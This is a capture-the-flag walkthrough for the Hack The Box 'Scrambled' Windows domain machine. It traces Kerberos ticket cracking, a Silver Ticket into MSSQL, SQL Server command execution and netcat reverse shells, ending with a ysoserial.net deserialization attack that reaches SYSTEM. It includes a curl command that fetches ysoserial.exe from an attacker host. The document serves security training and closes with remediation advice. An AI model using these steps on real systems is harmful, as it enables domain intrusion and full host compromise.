# Scrambled — Hack The Box Walkthrough

A walkthrough of the **Scrambled** machine on Hack The Box, covering Windows Active Directory reconnaissance, web application enumeration, Kerberos and SMB enumeration, ticket-based authentication, MSSQL access, service-account impersonation, and a .NET deserialization vulnerability leading to SYSTEM access.

The initial Nmap scan identifies a Windows domain controller in the `scrm.local` domain, with Active Directory services and an MSSQL service exposed. Gobuster discovers web content, including a support page that provides instructions for enabling debug logging in the Sales Order Client. The SMB shares contain a network security document, but no direct credential or access path is found there.

The walkthrough then investigates Kerberos authentication and cached ticket material. The original notes describe an Impacket compatibility issue with older versions and the need to use the domain controller hostname rather than its IP address with Kerberos ticket operations. A service ticket is obtained and cracked offline, but the recovered credentials do not authenticate directly to the other exposed services. The next step uses a Silver Ticket and the available Kerberos cache to access MSSQL.

MSSQL enumeration reveals the `ScrambleHR` database and a `UserImport` table containing credentials for the `MicsSvc` service account. The account is not usable through WinRM, so the walkthrough uses SQL Server functionality and a network utility to execute a command as the service identity. Further enumeration of the Sales Order Client files reveals a .NET deserialization attack path. The walkthrough uses `ysoserial.net` to generate a payload, sends it to the application listener on port `4411`, and obtains a SYSTEM shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. IP addresses, domain names, credentials, hashes, tickets and flags are lab-specific. Secrets and flag values are intentionally represented by placeholders in this public-facing documentation.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Scrambled |
| Operating System | Windows Server 2019 |
| Domain | `scrm.local` |
| Domain Controller | `dc1.scrm.local` |
| Primary Services | DNS, Kerberos, LDAP, SMB, MSSQL |
| Initial Enumeration | Nmap, Gobuster, SMB and Kerberos |
| Initial Access Path | Kerberos ticket / Silver Ticket workflow |
| Database | Microsoft SQL Server |
| Database | `ScrambleHR` |
| Service Account | `MicsSvc` |
| Privilege Escalation | .NET deserialization |
| Tools | Nmap, Gobuster, Impacket, Hashcat, MSSQLClient, Netcat, PowerShell, ysoserial.net |
| Final Access | `NT AUTHORITY\SYSTEM` |

## Scope

The assessment covers network and service discovery, web directory enumeration, support-page review, SMB share enumeration, Kerberos ticket acquisition and offline analysis, Silver Ticket creation, MSSQL authentication and database enumeration, service-account credential discovery, SQL Server command execution, Windows account impersonation, application file inspection, .NET deserialization analysis, payload generation and SYSTEM-level command execution.

## Objectives

- Identify the domain controller and exposed services.
- Enumerate the web application and discover relevant support content.
- Review SMB shares for useful information.
- Investigate Kerberos authentication and ticket behavior.
- Obtain and analyse the relevant service ticket.
- Create and use a Silver Ticket for the MSSQL service.
- Enumerate the SQL Server databases and tables.
- Identify the `MicsSvc` service-account information.
- Obtain command execution in the service-account context.
- Inspect the Sales Order Client application files.
- Identify the deserialization attack surface.
- Generate and deliver a suitable .NET payload.
- Obtain SYSTEM access and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `SMB` · `Kerberos` · `Impacket` · `Hashcat` · `Silver Ticket` · `MSSQL` · `MSSQLClient` · `Netcat` · `PowerShell` · `Windows Service Accounts` · `.NET Deserialization` · `ysoserial.net`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Web and SMB enumeration
        |
        v
Kerberos ticket investigation
        |
        v
Obtain service-ticket material
        |
        v
Offline ticket password analysis
        |
        v
Silver Ticket workflow for MSSQL
        |
        v
Authenticate to SQL Server
        |
        v
Enumerate ScrambleHR database
        |
        v
Discover MicsSvc service-account data
        |
        v
SQL Server command execution
        |
        v
Run command as MicsSvc
        |
        v
Inspect Sales Order Client files
        |
        v
Identify .NET deserialization path
        |
        v
Generate ysoserial.net payload
        |
        v
Deliver payload through application listener
        |
        v
NT AUTHORITY\SYSTEM
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server host exposing Active Directory services, SMB and Microsoft SQL Server. The domain information points to `scrm.local`. The screenshots on page 1 show the initial service scan and additional enumeration output.

![Scrambled evidence 01 — Nmap service and version scan](assets/scrambled-stage-01.png)

![Scrambled evidence 02 — Additional Nmap enumeration output](assets/scrambled-stage-02.png)

### 2. Web Directory Enumeration

Enumerate the web server for hidden paths and application content:

```bash
gobuster dir \
  -u http://<TARGET_IP>/ \
  -w /usr/share/wordlists/dirb/common.txt
```

The screenshot shows Gobuster discovering web paths. Review the discovered pages manually, especially content related to the Sales Order Client and support process.

![Scrambled evidence 03 — Gobuster web enumeration](assets/scrambled-stage-03.png)

### 3. Review the Support Page and Username Information

The support page contains instructions for enabling debug logging in the Sales Order Client. It asks users to reproduce an issue and provide a generated log file. This reveals useful information about the client application and its troubleshooting behavior.

![Scrambled evidence 04 — Support page and debug logging instructions](assets/scrambled-stage-04.png)

The Sales Order Client login interface also exposes an option to enable debug logging. The screenshots show the client options window and the logging configuration. These details become relevant when investigating the application later in the walkthrough.

![Scrambled evidence 05 — Sales Order Client login and debug option](assets/scrambled-stage-05.png)

![Scrambled evidence 06 — Sales Order Client debug logging configuration](assets/scrambled-stage-06.png)

## SMB and Kerberos Enumeration

### 4. Enumerate SMB Shares

Use an SMB enumeration tool to list available shares and inspect their permissions:

```bash
smbclient -L //<TARGET_IP>/ -N
```

The source walkthrough lists shares including `ADMIN$`, `C$`, `HR`, `IPC$`, `IT`, `NETLOGON`, `Public`, `Sales` and `SYSVOL`. The `Public` share contains a network security document, but the notes indicate that it does not provide a direct route to access.

![Scrambled evidence 07 — SMB enumeration output](assets/scrambled-stage-07.png)

### 5. Review Accessible Share Content

The walkthrough retrieves and reviews `Network Security Changes.pdf` from the Public share. The notes report that the document does not contain anything important for the attack path, and the other inspected shares do not reveal a useful direct lead.

![Scrambled evidence 08 — Public share and downloaded document](assets/scrambled-stage-08.png)

## Kerberos Ticket and Silver Ticket Workflow

### 6. Investigate Kerberos Ticket Acquisition

The initial Impacket ticket operation encounters a hostname-related issue. The source notes explain that the older script version did not handle the environment as expected and that the domain controller's fully qualified hostname should be used for the Kerberos operation.

The screenshot shows the initial error and the accompanying troubleshooting note.

![Scrambled evidence 09 — Initial Kerberos ticket operation](assets/scrambled-stage-09.png)

### 7. Account for the Impacket Version Difference

The original notes reference an Impacket issue involving `GetUserSPNs.py` and Kerberos hostname handling. The workaround described in the document is to use the domain controller's fully qualified domain name rather than its IP address when operating with a Kerberos cache.

Reference: [Impacket issue #1206](https://github.com/fortra/impacket/issues/1206)

The screenshot contains the version-specific workaround and example. Tool behavior can differ between releases, so check the syntax supported by the installed version.

![Scrambled evidence 10 — Impacket Kerberos hostname workaround](assets/scrambled-stage-10.png)

### 8. Use the Domain Controller Hostname

The walkthrough retries the Kerberos operation using the domain controller hostname. In newer versions, the notes indicate using the `-dc-host` option instead of the older `-dc-ip` approach for the relevant operation.

Use the option supported by your installed Impacket version and ensure the domain controller hostname resolves to the lab target.

![Scrambled evidence 11 — Kerberos operation using the domain controller hostname](assets/scrambled-stage-11.png)

### 9. Review the Ticket Material

The resulting output contains the ticket material used by the next stage. The screenshot shows the Kerberos ticket output and the associated account/service information. Treat ticket files and hashes as credentials.

![Scrambled evidence 12 — Kerberos ticket output](assets/scrambled-stage-12.png)

### 10. Perform Offline Ticket Password Analysis

The source walkthrough tests the ticket material with Hashcat. Use the mode corresponding to the exact Kerberos hash format collected:

```bash
hashcat -m <KERBEROS_HASH_MODE> <TICKET_HASH_FILE> <WORDLIST>
```

The screenshot shows the cracking process and result. The recovered credential did not authenticate to the other services tested in the walkthrough, so the assessment pivots to a Silver Ticket workflow rather than treating the password as general-purpose access.

![Scrambled evidence 13 — Hashcat ticket analysis](assets/scrambled-stage-13.png)

### 11. Create the Silver Ticket

The source notes proceed by creating a Silver Ticket for the MSSQL service and exporting the resulting Kerberos cache. The ticket is then made available to Impacket through the Kerberos cache environment variable.

The exact account, service principal, domain SID and key material must match the current lab environment. Do not reuse ticket material from another machine or publish it.

![Scrambled evidence 14 — Silver Ticket creation and cache export](assets/scrambled-stage-14.png)

### 12. Configure the Kerberos Cache

Set the Kerberos cache environment variable to the ticket file created in the previous step:

```bash
export KRB5CCNAME='<TICKET_CACHE_FILE>'
```

The screenshot shows the cache being exported for subsequent Impacket operations.

![Scrambled evidence 15 — Kerberos cache configuration](assets/scrambled-stage-15.png)

### 13. Convert the Recovered Password Material to NTLM Format

The walkthrough notes that the available Kerberos hash/password material needs to be converted to the NTLM format for a later operation. The screenshot shows an NTLM password-hashing utility being used.

Treat the converted value as credential material. Do not place the value in the public README or commit it to source control.

![Scrambled evidence 16 — NTLM password-hash conversion](assets/scrambled-stage-16.png)

### 14. Use the Cached Administrator Ticket

The source walkthrough exports an Administrator ticket cache and uses it for the database connection. The screenshot shows the `KRB5CCNAME` environment variable being set to the Administrator cache.

```bash
export KRB5CCNAME='<ADMINISTRATOR_TICKET_CACHE>'
```

The cache is sensitive authentication material and should be protected like a password.

![Scrambled evidence 17 — Administrator Kerberos cache export](assets/scrambled-stage-17.png)

## MSSQL Enumeration and Command Execution

### 15. Connect to MSSQL

Use the cached Kerberos context to connect to the SQL Server instance with the appropriate Impacket MSSQL client. The source screenshot shows a successful connection to the database service.

```bash
impacket-mssqlclient \
  -k \
  -no-pass \
  '<SQL_SERVICE_PRINCIPAL>'
```

Adjust the target and service principal to match the environment and the ticket cache. The screenshot documents the SQL Server connection.

![Scrambled evidence 18 — MSSQL connection using Kerberos](assets/scrambled-stage-18.png)

### 16. Enumerate Databases and Tables

List the available databases:

```sql
SELECT name, database_id FROM sys.databases;
```

The source screenshot shows the `ScrambleHR` database. It then enumerates the tables in that database:

```sql
USE ScrambleHR;
SELECT TABLE_NAME
FROM INFORMATION_SCHEMA.TABLES;
```

The results include `Employees`, `UserImport` and `Timesheets`.

![Scrambled evidence 19 — SQL Server database enumeration](assets/scrambled-stage-19.png)

### 17. Inspect the UserImport Table

The walkthrough queries the `UserImport` table and discovers service-account information associated with `MicsSvc`. The screenshot shows the imported account details, including a credential field. The actual secret is omitted here.

```sql
SELECT *
FROM ScrambleHR.dbo.UserImport;
```

The retrieved credential does not provide an Evil-WinRM session, so the walkthrough uses SQL Server command execution to run a process in the database service context.

![Scrambled evidence 20 — UserImport table and service-account information](assets/scrambled-stage-20.png)

### 18. Enable and Validate SQL Server Command Execution

The source walkthrough enables the SQL Server functionality required to execute an operating-system command and validates the resulting context. The screenshot shows the SQL configuration changes and a command execution test.

Only perform these actions in the authorised lab. Enabling operating-system command execution through SQL Server materially increases the impact of database compromise.

![Scrambled evidence 21 — SQL Server command execution configuration](assets/scrambled-stage-21.png)

### 19. Transfer the Network Utility

The walkthrough transfers `nc64.exe` to the target and prepares to use it for a callback. The source screenshot shows the transfer and the command used to launch the utility from the SQL Server context.

![Scrambled evidence 22 — Preparing the network utility through SQL Server](assets/scrambled-stage-22.png)

### 20. Receive a Shell as MicsSvc

Start a listener on the attacking machine:

```bash
nc -nvlp <LISTENER_PORT>
```

The callback screenshot shows a Windows command shell. The identity check returns:

```text
scrm\micsvc
```

This confirms command execution as the `MicsSvc` service account.

![Scrambled evidence 23 — Netcat callback as MicsSvc](assets/scrambled-stage-23.png)

## User Access and Application Enumeration

### 21. Prepare the Service Account Context

The walkthrough uses the available service-account credential material to create a PowerShell credential object and execute a command under the `MicsSvc` identity. The screenshot shows the credential conversion and the account context being used.

Sensitive values are replaced with placeholders and should not be copied from screenshots into a public repository.

![Scrambled evidence 24 — Preparing the MicsSvc credential context](assets/scrambled-stage-24.png)

### 22. Execute a Command as MicsSvc

The source notes use PowerShell remoting/credential handling to confirm the identity of the second account. The screenshot shows the command and its resulting account context.

![Scrambled evidence 25 — Executing a command under the MicsSvc identity](assets/scrambled-stage-25.png)

### 23. Confirm the User Flag

The walkthrough obtains access to the `MicsSvc` user profile and reads the user flag from its Desktop. The screenshot shows the file and the resulting output. The flag value is intentionally omitted.

![Scrambled evidence 26 — User flag retrieval](assets/scrambled-stage-26.png)

## .NET Deserialization and SYSTEM Access

### 24. Inspect the Sales Order Client Files

The walkthrough enumerates the Sales Order Client installation directory:

```powershell
cd "C:\Shares\IT\Apps\Sales Order Client"
dir
```

The directory contains `ScrambleClient.exe` and `ScrambleLib.dll`. The source notes identify these two files as the next investigation target because their behavior suggests a .NET deserialization attack surface.

![Scrambled evidence 27 — Sales Order Client application files](assets/scrambled-stage-27.png)

### 25. Validate the Application's Network Behavior

The source walkthrough uses a listener to observe the application's connection behavior for the executable and DLL. The screenshots show separate connection attempts and the application components reaching the controlled listener.

![Scrambled evidence 28 — Application DLL and executable connection tests](assets/scrambled-stage-28.png)

![Scrambled evidence 29 — Listener output for the application components](assets/scrambled-stage-29.png)

### 26. Obtain ysoserial.net

The notes use `ysoserial.net` to generate a .NET deserialization payload. The original document references release `v1.36`:

[ysoserial.net releases](https://github.com/pwntester/ysoserial.net/releases/tag/v1.36)

Use a trusted release and validate the binary before running it. The source walkthrough downloads the executable to the target for payload generation.

![Scrambled evidence 30 — ysoserial.net payload-generation stage](assets/scrambled-stage-30.png)

### 27. Generate the Deserialization Payload

The source notes describe generating a payload and delivering it to the application listener on port `4411`. The screenshot shows the payload-generation command and its output.

The payload is environment-specific: the callback address, port, executable path and target application behavior must match the authorised lab setup. The generated payload is not reproduced in this README.

![Scrambled evidence 31 — Generated .NET deserialization payload](assets/scrambled-stage-31.png)

### 28. Transfer ysoserial.net to the Target

The walkthrough downloads `ysoserial.exe` to the target's `C:\ProgramData` directory and verifies that the file is present.

```powershell
curl http://<ATTACKER_IP>/ysoserial.exe -o ysoserial.exe
dir
```

The screenshot shows the transfer and the resulting file listing.

![Scrambled evidence 32 — Downloading ysoserial.net to the target](assets/scrambled-stage-32.png)

### 29. Generate the Payload with the Required Execution Context

The source notes explain that generating the Base64 command locally did not work as expected, so the payload was generated from a Windows 10 environment. The screenshot shows the `ysoserial.exe` invocation and the generated Base64 payload.

The payload uses a process-token context and a callback command. Do not expose the resulting payload or callback details in a public repository.

![Scrambled evidence 33 — PowerShell payload generation](assets/scrambled-stage-33.png)

### 30. Deliver the Payload to the Application Listener

The generated payload is sent to the application listener on port `4411`, as described in the source walkthrough. The screenshot shows the payload being submitted and the corresponding listener output.

![Scrambled evidence 34 — Payload delivery to port 4411](assets/scrambled-stage-34.png)

### 31. Obtain the SYSTEM Shell

Start a listener on the callback port configured in the lab payload:

```bash
nc -nvlp <CALLBACK_PORT>
```

The final callback screenshot shows a Windows command shell. Verify the security context:

```cmd
whoami
```

The output confirms:

```text
nt authority\system
```

This establishes SYSTEM-level command execution on the target.

![Scrambled evidence 35 — SYSTEM callback](assets/scrambled-stage-35.png)

### 32. Retrieve the Root Flag

Navigate to the Administrator Desktop and retrieve the root flag:

```cmd
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot shows the Administrator Desktop and `root.txt`. The flag value is intentionally omitted from this README.

![Scrambled evidence 36 — Administrator Desktop and root flag](assets/scrambled-stage-36.png)

![Scrambled evidence 37 — Final root flag confirmation](assets/scrambled-stage-37.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Kerberos ticket material can be obtained and analysed | High | May expose service credentials or ticket keys |
| Ticket-based authentication can be used to access MSSQL | Critical | Provides database access beyond the initially available credentials |
| Sensitive service-account data is stored in `ScrambleHR.dbo.UserImport` | Critical | Exposes credentials for `MicsSvc` |
| SQL Server command execution is available | Critical | Enables operating-system command execution from the database context |
| Sales Order Client contains a .NET deserialization attack surface | Critical | Can allow attacker-controlled payload execution |
| Deserialization payload executes with SYSTEM privileges | Critical | Results in full host compromise |

## Remediation Recommendations

- Restrict access to Kerberos service tickets and monitor unusual ticket requests.
- Use strong, unique service-account credentials and rotate credentials that may have been exposed.
- Avoid storing plaintext or recoverable passwords in application database tables.
- Protect SQL Server databases containing account and authentication information with strict access controls.
- Disable SQL Server operating-system command execution features when they are not required.
- Run SQL Server services under dedicated, least-privileged identities.
- Restrict MSSQL network access to approved application hosts and administrators.
- Review Kerberos service principal names and service-account permissions.
- Avoid relying on Silver Tickets as a security boundary; monitor service-ticket anomalies and protect service-account keys.
- Review the Sales Order Client for unsafe .NET deserialization.
- Do not deserialize untrusted or attacker-controlled data using insecure formatters.
- Replace unsafe serialization mechanisms with safer, schema-validated formats.
- Validate and authenticate data before processing it.
- Run application components with the minimum privileges required.
- Restrict application network access and monitor unexpected outbound connections.
- Monitor suspicious child processes launched by SQL Server and desktop application services.
- Monitor changes and execution from sensitive directories such as `C:\ProgramData`.
- Rotate service-account and domain credentials after suspected compromise.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Impacket](https://github.com/fortra/impacket)
- [Impacket issue #1206](https://github.com/fortra/impacket/issues/1206)
- [Hashcat](https://hashcat.net/hashcat/)
- [Netcat](https://nc110.sourceforge.io/)
- [ysoserial.net](https://github.com/pwntester/ysoserial.net)
- [Microsoft — SQL Server documentation](https://learn.microsoft.com/en-us/sql/sql-server/)
- [Microsoft — .NET security guidance](https://learn.microsoft.com/en-us/dotnet/standard/security/)
- [OWASP — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)

---

*All 37 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order. They cover Nmap reconnaissance; Gobuster and web support enumeration; Sales Order Client debug settings; SMB share enumeration; Kerberos ticket troubleshooting and hostname workaround; ticket cracking; Silver Ticket and cache handling; MSSQL access and database enumeration; UserImport service-account discovery; SQL command execution; MicsSvc callback and user flag; Sales Order Client file inspection; application connection tests; ysoserial.net download and payload generation; payload delivery; SYSTEM callback; and root-flag retrieval. Credentials, ticket material, generated payloads and flag values are not reproduced in this README.*
